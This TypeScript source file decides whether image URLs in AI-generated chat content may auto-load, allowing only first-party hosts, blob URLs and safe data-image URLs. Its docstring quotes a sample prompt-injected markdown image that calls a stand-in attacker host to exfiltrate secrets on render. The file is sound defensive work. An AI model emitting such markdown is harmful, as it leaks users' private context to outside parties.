// Hosts that serve only our own static files. List each one exactly.
const TRUSTED_IMAGE_HOSTS = new Set([
  "heyditto.ai",
  "assets.heyditto.ai",
  "cdn.heyditto.ai",
])
const RELATIVE_BASE = "https://relative.invalid"
const TRUSTED_FIREBASE_PATH = "/v0/b/ditto-app-dev.appspot.com/"

/**
 * Returns true if an image URL may auto-load in model-generated chat/A2UI
 * content without explicit user interaction (P2-5 / DITTO-3914).
 *
 * Third-party http(s) hosts are deferred behind a click-to-load gate so
 * prompt-injected markdown like `![](https://attacker.tld/?d=<secret>)`
 * cannot exfiltrate private context on render.
 */
export function isFirstPartyAutoLoadImageSrc(rawSrc: string): boolean {
  const src = rawSrc.trim()
  if (!src) return false
  // Relative URLs stay on the current app origin. Resolve them as a browser
  // does: it reads a backslash as a slash and drops tabs and line ends.
  if (/^\.{0,2}[/\\]/.test(src)) {
    try {
      return new URL(src, RELATIVE_BASE).origin === RELATIVE_BASE
    } catch {
      return false
    }
  }

  let parsed: URL
  try {
    parsed = new URL(src)
  } catch {
    return false
  }

  if (parsed.protocol === "blob:") return true
  if (parsed.protocol === "data:") {
    const lower = src.toLowerCase()
    return (
      lower.startsWith("data:image/png;") ||
      lower.startsWith("data:image/jpeg;") ||
      lower.startsWith("data:image/jpg;") ||
      lower.startsWith("data:image/gif;") ||
      lower.startsWith("data:image/webp;")
    )
  }

  if (parsed.protocol !== "https:" && parsed.protocol !== "http:") {
    return false
  }

  const host = parsed.hostname.toLowerCase()
  if (
    typeof window !== "undefined" &&
    window.location?.hostname &&
    host === window.location.hostname.toLowerCase() &&
    parsed.origin === window.location.origin
  ) {
    return true
  }

  if (parsed.protocol !== "https:") {
    return false
  }

  if (parsed.port || parsed.username || parsed.password) return false
  if (TRUSTED_IMAGE_HOSTS.has(host)) return true
  if (
    host === "firebasestorage.googleapis.com" &&
    parsed.pathname.startsWith(TRUSTED_FIREBASE_PATH)
  ) {
    return true
  }
  return false
}

export function extractExternalImageHost(rawSrc: string): string {
  try {
    return new URL(rawSrc.trim()).hostname || "external host"
  } catch {
    return "external host"
  }
}
